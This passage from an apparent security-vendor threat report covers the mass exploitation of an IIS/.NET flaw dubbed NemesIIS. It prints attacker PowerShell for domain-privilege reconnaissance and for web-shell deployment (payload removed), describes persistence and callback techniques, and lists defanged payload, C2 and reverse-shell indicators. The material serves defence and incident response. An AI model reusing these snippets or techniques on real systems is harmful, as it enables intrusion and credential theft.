``$g = (whoami /groups) -join "`n"   $da = 'NO'; if ($g -match 'Domain Admins') { $da='YES' }   $ea = 'NO'; if ($g -match 'Enterprise Admins') { $ea='YES' }   $d=[ADSI]'LDAP://rootDSE'   $s=New-Object DirectoryServices.DirectorySearcher('LDAP://'+$d.defaultNamingContext)   $s.PageSize=5000   $s.Filter='(objectCategory=user)'; $u=$s.FindAll().Count   $s.Filter='(objectCategory=computer)'; $c=$s.FindAll().Count   "DA=$da"; "EA=$ea"; "USERS=$u"; "COMPUTERS=$c"``

The KEY=value output reads like victim scoring: how privileged the foothold is and how large the estate behind it. A script tagged MASSDEPLOY2 wrote one web shell into several sites at once, keeping a backup of any file it replaced (payload removed):

`$b=[Convert]::FromBase64String("<web shell>")   $r=@("C:\inetpub\wwwroot","C:\Inetpub\vhosts")   ...   $f=Join-Path $p "cache.aspx"   if(Test-Path $f){Copy-Item $f "$f.bak-nm" -Force}   [IO.File]::WriteAllBytes($f,$b)   "OK $p"`

We also saw a local administrator account named WsUsUpd created through a batch file, an MSI installed straight from a URL with msiexec /q /i, and execution confirmed out of band with a curl request to a webhook\[.\]site URL ending in /nemesiis-oob.

## What We See: A Threat Landscape Reality

NemesIIS is being actively exploited by numerous independent clusters of threat operators across the entire spectrum of capability. This includes established state-level activity, thorough established RaaS/MaaS/FaaS providers and operators, as well as non-skilled commodity crimeware operations and frameworks. Exploitation of this flaw has already reached commodity level and did so at a rapid pace. That pace and velocity should be viewed as the current norm.

Opportunistic exploitation and monetization of these flaws is trivial and considered low-hanging fruit for enterprising threat actors and operations. Within hours of Microsoft’s public patching of NemesIIS, the criminal ‘underground’ started to socialize targeting data and associated tooling and OSINT data. Within days, ransomware operations had commoditized the flaw.

![timeline\_milestones\_nemisIIS.jpg](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a90a261e48e870f5.jpg)

### Who is cashing in

-   Sellers and brokers: BLACKNET-00 / 'Hacker Godd' ($60 kit, then $100; a US gov-education target; a college camera-server claim), Netbot (596K IIS targets as a service), IRDefacer / LearnExploit (free lab, $1.50 add-on), and Indonesian shell markets (ASPX-only shells on day 2).
-   Hacktivists: BNCT_1360, HEXSO2-BY ('Microsoft IIS' government defacements), Tegal Cyber Team (IISniper shells), and SuBoXone / AngelicHackerz (a WhatsApp mass-hitter script).
-   Operators in public reporting: an ARTEX AI-framework user (81 US government servers in 13 h; the DOJ breach), the Autohunt worm (ESET), Mallox and '.sorry' ransomware crews, and TDGate, NukeRAT and FleetAgent operators.

![HEXSO2-BY\_MS\_ISS\_defacement.jpg](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d5db31f5896b097c.jpg) ![suboxone\_angelichackerz.jpg](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ad956ecec5c31424.jpg)

### What they deploy

ASPX web shells first. Then XMRig miners, TDGate (stealer and proxy pool), NukeRAT (Go post-exploitation framework), FleetAgent and Havoc C2. Escalation uses potato kits, LSASS dumping and DCSync, and machine-key theft keeps access after patching.

## Notable Examples of Tracked Activity in the Wild

-   Mallox (with Havoc): On day three, they reused a build first seen on November 30, 2026.
-   '.sorry': On day four, an MSBuild-loaded.NET locker encrypts IIS logs and takes contact over qTox (Huntress).
-   BlackNet-00 (*aka* BlackNet RaaS): Openly advertising/selling targeting data for known-exposed hosts. This group focuses on Gov and ICS adjacent to the Infrastructure Destruction Squad. BLACKNET-00 brands itself a ransomware gang, with a.ccbn00 locker and a 'CartelCorp' alliance, but it acts on NemesIIS as a reseller and access broker. We have no evidence that its locker was delivered through the flaw. BlackNet is also heavily targeting Fortinet devices at this time.

![blacknet00\_chat.jpg](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f18871d5c8820e48.jpg)

## Remediation

> Everything described in this blog is detected by SentinelOne, either statically or behaviorally. This includes all samples we analyzed, as well as the post-exploitation behavior listed above.

Treat any server showing this activity as compromised. It reflects code execution, not just an attempt.

-   Patch. Install the December 8.NET Framework security update listed in Microsoft's advisory for each Windows and.NET Framework combination, then reboot the server (restarting IIS or recycling application pools is not enough), starting with internet-facing IIS servers. Also apply the December 10 out-of-band update for CVE-2026-105519, a separate actively exploited IIS flaw that the NemesIIS patch does not fix. Where patching has to wait, disable ASP.NET on servers that do not need it, restrict access to the server, apply Microsoft's Azure WAF rules, or set Switch.System.IO.UseLegacyPathHandling to false in web.config after testing. That switch works only for.NET Framework 4.x applications, not 2.0 to 3.5 ones, so for those that rely on the other controls, check that urlLinePragmas is not set to true. Microsoft notes that these controls may not stop every exploit variant. Patching does not remove access gained before it.
-   Rotate the machineKey. Generate new validation and decryption keys on every affected server and every server that shares them (web farms), then invalidate sessions and authentication tickets. Setting explicit keys does not reset registry-backed auto-generated keys, so where an application relies on auto-generated or application-managed keys, use its supported recovery procedure. A stolen key lets the attacker forge ViewState and regain code execution after patching.
-   Rotate secrets. Assume everything the application pool identity can read is exposed: connection strings, database credentials, cloud and LLM API keys, and certificates or private keys in web roots and user profiles.
-   Remove web shells. Check web roots, aspnet_client,.well-known and application subfolders for new.aspx files (random eight-letter names, fm\_<hex>.aspx, \_vti\_<hex>.aspx, iisstart.aspx, cache.aspx, Core_v<digits>.aspx), and check Temporary ASP.NET Files for malicious compiled assemblies.
-   Remove persistence. Delete the WinComponent Run keys and startup shortcut, the WinComponent, WinUpdate and WinWatchdog scheduled tasks, and dropped binaries and sideloading pairs in C:\\ProgramData, C:\\Users\\Public and C:\\Windows\\Temp.
-   Treat SYSTEM-level compromise as full compromise. If GodPotato or similar tooling ran, assume the host is fully compromised and consider rebuilding it.
-   Hunt web and host logs. Search IIS access and HTTPERR logs since December 8 for %E2%80%9C, %E2%80%9D, %EF%BC%82, %E2%80%A8 or %E2%80%A9 in the path, cookieless tokens such as /(X( or /(S(, /.../ or /..%20/ segments, and aspnet_webadmin or WinSxS paths, whatever the response code. On the host, look for unexpected vbc.exe compilation under w3wp.exe and for the execution-harness sentinels above (NEMESIIS-END, NEMESIIS-EXEC, NEMESIIS-HIT, NEMGUARD, ENDNMSS, \__NEMESIIS_END\_\_).
-   Check for lateral movement. Look for tunnelling clients (Chisel), remote access tools (AnyDesk), reverse shells and AD queries from web servers, and review the domain accounts and hosts the server could reach.
-   Harden. Remove application pool write access to web roots and executable folders, run application pools under least-privilege identities, and restrict egress from web servers to what the application needs.

## Indicators of Compromise (IOCs)

The indicators below are defanged.

### Network and payload URLs

| **Indicator** | **Role** |
| --- | --- |
| hxxp://45\[.\]86\[.\]68\[.\]64/1.ps1 | PowerShell IEX cradle, the most common payload |
| hxxp://182\[.\]255\[.\]88\[.\]100/install-1.bat | certutil download, run as %TEMP%\\i.bat |
| hxxps://179\[.\]43\[.\]175\[.\]22\[.\]nip\[.\]io/dl/avkiller_2d.zip, /dl/v8agent.exe | AV killer (zoom.exe) then agent winsvc.exe with persistence |
| hxxps://c2\[.\]179\[.\]43\[.\]183\[.\]154\[.\]sslip\[.\]io/dl/nk_fud_a.exe, hxxps://179\[.\]43\[.\]183\[.\]154/dl/nk_fud_multi4.exe | Loader downloads |
| hxxp://130\[.\]94\[.\]109\[.\]54/x.ps1, hxxp://149\[.\]104\[.\]83\[.\]63/x.ps1 | PowerShell scripts saved as.dat |
| hxxp://132\[.\]243\[.\]175\[.\]158:8008/FinalNimAgent.exe | Nim agent, run as iis2.exe |
| hxxp://154\[.\]66\[.\]106\[.\]155:8080/msedge.exe | Saved as svchost.exe |
| hxxp://104\[.\]233\[.\]151\[.\]35/is/psl.exe, libpsl-5.dll, libpsl-5.txt | Suspected DLL sideload set |
| hxxp://162\[.\]35\[.\]108\[.\]23/runtime.png, agent.png | DLL disguised as PNG, run via rundll32 |
| hxxps://cloud\[.\]hello-guitar\[.\]com/apps/richdocumentscode/dlllhost.exe, searcher.aspx | Payload and web shell |
| hxxp://2\[.\]56\[.\]122\[.\]244/setup_wm.patched.exe, /pwn, /loaded | Download chain |
| hxxp://206\[.\]187\[.\]203\[.\]9:5210/svchost.exe | Payload |
| hxxps://kargotakibi\[.\]org/keyy.txt, /inc.txt | Staged content |
| hxxp://209\[.\]99\[.\]185\[.\]133:8443/net-loader-v3.ps1 | .NET loader script |
| hxxp://195\[.\]58\[.\]140\[.\]157/JavaLogger.exe | Payload |
| hxxp://cloudharborr\[.\]com:8000/form.aspx | Web shell |
| hxxp://186\[.\]123\[.\]145\[.\]205:81/public.exe | Payload |
| hxxp://uplservice\[.\]com/create.exe, hxxp://sendio\[.\]si/create.exe, /www.exe | Payloads |
| hxxp://3\[.\]21\[.\]38\[.\]11:88/google/MicrosoftUpdateService.exe | Payload |
| hxxp://5\[.\]230\[.\]251\[.\]53:8001/filemanager.aspx, /mkf_new.aspx | Web shells |
| hxxp://70\[.\]34\[.\]206\[.\]199:8000/w.aspx | Web shell drop (Core_v12161.aspx) |
| hxxps://146\[.\]70\[.\]147\[.\]23:443/download/hello_main.aspx | Web shell |
| hxxp://38\[.\]60\[.\]199\[.\]128/xmloader_inst_q.b64, /x.ps1, hxxp://79\[.\]124\[.\]60\[.\]210:8099/s.ashx, hxxps://45\[.\]76\[.\]236\[.\]183:8443/udl.exe | Loader, handler and payload |
| hxxp://2\[.\]59\[.\]219\[.\]38:8151/searcher.aspx, hxxp://196\[.\]251\[.\]102\[.\]210:8080/7DpULZQg4.hta | Web shell and HTA |
| hxxp://93\[.\]152\[.\]211\[.\]221:8082/PrintSpoofer64.exe, hxxp://xuanmom\[.\]com/GodPotato_packed_nogate.exe, hxxp://46\[.\]19\[.\]138\[.\]202/efs.cs | Privilege escalation tools |
| hxxp://149\[.\]56\[.\]17\[.\]168:8384/t/.../machinekey-native-stage.ps1, hxxp://197\[.\]255\[.\]224\[.\]29:8384/t/.../ | machineKey and potato staging servers |
| hxxp://206\[.\]188\[.\]197\[.\]50:8080/chisel.exe, GodPotato-NET4.exe,:9090/gp\*.ps1 | Tool staging |
| hxxps://212\[.\]129\[.\]4\[.\]209/c2.ashx | Web shell C2 endpoint |
| hxxp://194\[.\]165\[.\]16\[.\]156:8160,:8137 (s5a.ps1, ping.txt); Chisel server 194\[.\]165\[.\]16\[.\]156:18443 | Staging and tunnel |
| hxxp://23\[.\]94\[.\]28\[.\]167:8080/ps.exe, /x.txt; hxxp://82\[.\]41\[.\]132\[.\]11/win2.exe | Payloads |
| hxxp://54\[.\]207\[.\]171\[.\]49:8080/rig.exe, /config.json; hxxps://94\[.\]183\[.\]156\[.\]20\[.\]sslip\[.\]io/miner/guard.ps1; hxxps://4399\[.\]sarl/XMR/ASP.NET.bat | Cryptominer |
| hxxp://144\[.\]208\[.\]127\[.\]163:58129/softwareupdates.exe, sspicli.dll | Suspected sideload payloads |
| hxxp://200\[.\]125\[.\]32\[.\]102:8080/m63.exe, hxxp://92\[.\]44\[.\]163\[.\]16:80/m51.exe | Miner payloads |
| hxxp://185\[.\]163\[.\]204\[.\]100/AnyDeskSetup.exe | AnyDesk remote access install |
| 82\[.\]158\[.\]201\[.\]28:4541 | Reverse shell and TCP egress test |
| 129\[.\]226\[.\]91\[.\]205:8081 | PowerShell TcpClient reverse shell (rb.ps1) |
| hxxp://164\[.\]90\[.\]129\[.\]155/ | Receives base64-encoded whoami output by POST |
| tmpfiles\[.\]org (fucktrap, rexanbyp.ps1/.vbs) | Script hosting |
| ftalr-45-83-220-211\[.\]free\[.\]pinggy\[.\]net, lxegh-23-234-91-217\[.\]run\[.\]pinggy-free\[.\]link, ngylj-23-234-91-217\[.\]run\[.\]pinggy-free\[.\]link, gwwhz-173-249-252-81\[.\]free\[.\]pinggy\[.\]net | Pinggy tunnel hosts |
| hxxps://167\[.\]148\[.\]181\[.\]58/n.exe, /lpe2019.exe | Payload run as zsvc.exe; privilege escalation tool |
| hxxps://files\[.\]catbox\[.\]moe/coa1bx.dll | File with a.dll extension, saved and run as C:\\Windows\\Temp\\svchost.exe (shared file host: block the path, not the domain) |
| hxxps://pomf2\[.\]lain\[.\]la/f/ | Shared file host for.txt and.bin payloads (block the paths, not the domain) |
| \*.run.pinggy-free\[.\]link | Shared tunnel service, used as a fallback for FuckTrap.ps1 and FuckTrap.vbs |
| hxxp://82\[.\]41\[.\]132\[.\]11/Default.txt | Web shell, saved as Default.aspx in the web root |
| hxxp://151\[.\]243\[.\]18\[.\]14:8000/svchoooosts.exe | Payload |
| hxxp://83\[.\]229\[.\]120\[.\]114:8999/swt | Payload |
| hxxps://filebin\[.\]net/nemesiis2026/ | Shared file host for staged.ps1 scripts (block the path, not the domain) |
| hxxp://170\[.\]39\[.\]193\[.\]185:8000/ssr/Chrome-1.exe | Payload pulled with certutil |
| hxxp://38\[.\]22\[.\]91\[.\]171:8088/install.bat | certutil download, run as %TEMP%\\i.bat |
| hxxps://t3\[.\]storage\[.\]dev/nemesiis-f62f6eb1e096c9ef/bundles/ | Encrypted NEMB1 bundle (shared storage host: block the path) |
| hxxp://130\[.\]94\[.\]16\[.\]173/look/jv7.dat, k8d2x_622.dat, jv622cfg_light.json | Saved as jvld7.exe, jvp.dat and config.json in C:\\Windows\\Temp |
| hxxp://vta823e5r15w085x\[.\]cfd:8082/,:8080/sysinfo.dat; hxxp://206\[.\]238\[.\]178\[.\]71:8080/sysinfo.dat | Payload saved as %TEMP%\\si.exe |
| hxxp://66\[.\]245\[.\]221\[.\]62:8080/ps/ | PowerShell IEX cradle with per-target script names |
| hxxp://45\[.\]225\[.\]135\[.\]18:8081/z.msi | MSI installed with msiexec /q /i |
| hxxp://89\[.\]117\[.\]1\[.\]18:8080/cb | Saved as %TEMP%\\cb.ps1 and run |
| hxxp://167\[.\]172\[.\]148\[.\]209/35f56b102f.ps1 | PowerShell IEX cradle |
| hxxp://130\[.\]94\[.\]92\[.\]168/test.txt | Egress test |
| hxxp://185\[.\]163\[.\]204\[.\]100:8443/static/v1/ | BackHole Beacon C2 |
| hxxp://150\[.\]251\[.\]32\[.\]82:25506/lc.ps1 | PowerShell script, saved as %TEMP%\\p.ps1 and run hidden |
| hxxp://160\[.\]30\[.\]136\[.\]196:8080/chain.ps1 | PowerShell IEX cradle |
| hxxp://94\[.\]125\[.\]102\[.\]9:8989/run.exe | Payload pulled with certutil to C:\\Perflogs\\run.exe |
| hxxps://assets\[.\]static-cdn-delivery\[.\]org/p/udl.exe | Second host for udl.exe, saved as C:\\ProgramData\\w\\wl.exe |
| hxxps://38-86-78-97\[.\]sslip\[.\]io/nx-<16 hex>/tools/gp.exe | GodPotato, saved as C:\\Users\\Public\\gp.exe |
| hxxp://46\[.\]19\[.\]138\[.\]202/efsrun.ps1 | EfsPotato runner |
| hxxp://194\[.\]165\[.\]16\[.\]156:8160/r,:18098/ping-<computername>; hxxp://67\[.\]53\[.\]65\[.\]2:18098/ping-<computername> | Execution callbacks |
| 109\[.\]122\[.\]254\[.\]250 | Relay host in a chunk-delivered TCP relay script (are4.ps1) |
| pool\[.\]xmr\[.\]pw:4242 | Mining pool for an XMRig build |

### Files and persistence

| **Indicator** | **Type** |
| --- | --- |
| C:\\ProgramData\\winsvc.exe (also under EdgeUpdate and Users\\Public) | Agent payload |
| %TEMP%\\i.bat, C:\\Windows\\Temp\\svchost.exe, iis2.exe, zz.exe | Dropped payloads |
| C:\\Users\\Public\\Music\\AppVShNotify.exe with sspicli.dll, C:\\Users\\Public\\Libraries\\runtime.dll | Suspected sideload set |
| Core_v<digits>.aspx, <word>\_<word>\_<8 random chars>.aspx, utils_tmp\_\*.aspx, shell.aspx, wfupl.aspx, fm\_<hex>.aspx, \_vti\_<hex>.aspx, iisstart.aspx, cache.aspx | Web shells in web roots |
| machinekey-\*.ps1/.bin, get-machinekey.exe, GoEfsPotato-admin.exe, york-potato.bin, SigmaPotato.bin, deadpotato.bin | machineKey and potato tooling |
| Run key value WinComponent; scheduled tasks WinComponent, WinUpdate, WinWatchdog, WinHost, upjob | Persistence |
| C:\\Windows\\Temp\\nms<6 chars>.txt, %TEMP%\\o and %TEMP%\\e, markers NEMESIIS-END, NemesIISEND-9c1f, ARTEX-P5- | Toolkit artifacts |
| bi.exe, winint.exe, zsvc.exe | Agent and payload binaries |
| pjp<n>.exe, pgod<n>.exe, pspool.exe, lpe2019.exe | Privilege escalation tools |
| C:\\ProgramData\\w\\wl.exe, pc_stage.log | Payload and its staging log |
| C:\\ProgramData\\Microsoft\\Windows\\Caches\\WUHealth\\layera.ps1 | Script tied to the c2.ashx relay channel |
| C:\\Windows\\Temp\\mshlpda32.dll, sqhost.exe | Marker file, and a process the lpe2019.exe chain kills and deletes |
| C:\\Windows\\Temp\\MicrosoftUpdateDaemon.exe, C:\\ProgramData\\clever.exe, %TEMP%\\sv<4 hex>.exe | Dropped payloads |
| sp.exe, p64.exe, gp9.exe | PrintSpoofer and GodPotato copies |
| C:\\Windows\\Temp\\S.hiv, E.hiv | Saved SAM and SECURITY hives |
| sso-status.aspx | Web shell (one-line JScript eval) |
| NEMGUARD-SYNTAX-OK, NEMGUARD-HEARTBEAT, mutex NEMGUARD-<12 hex>-PREFLIGHT, user agent nemesiis-local-guard | NEMGUARD artifacts |
| Request headers X-C2-Key, X-Tok, X-NemesIIS | Relay channel, BackHole Beacon and NEMGUARD |
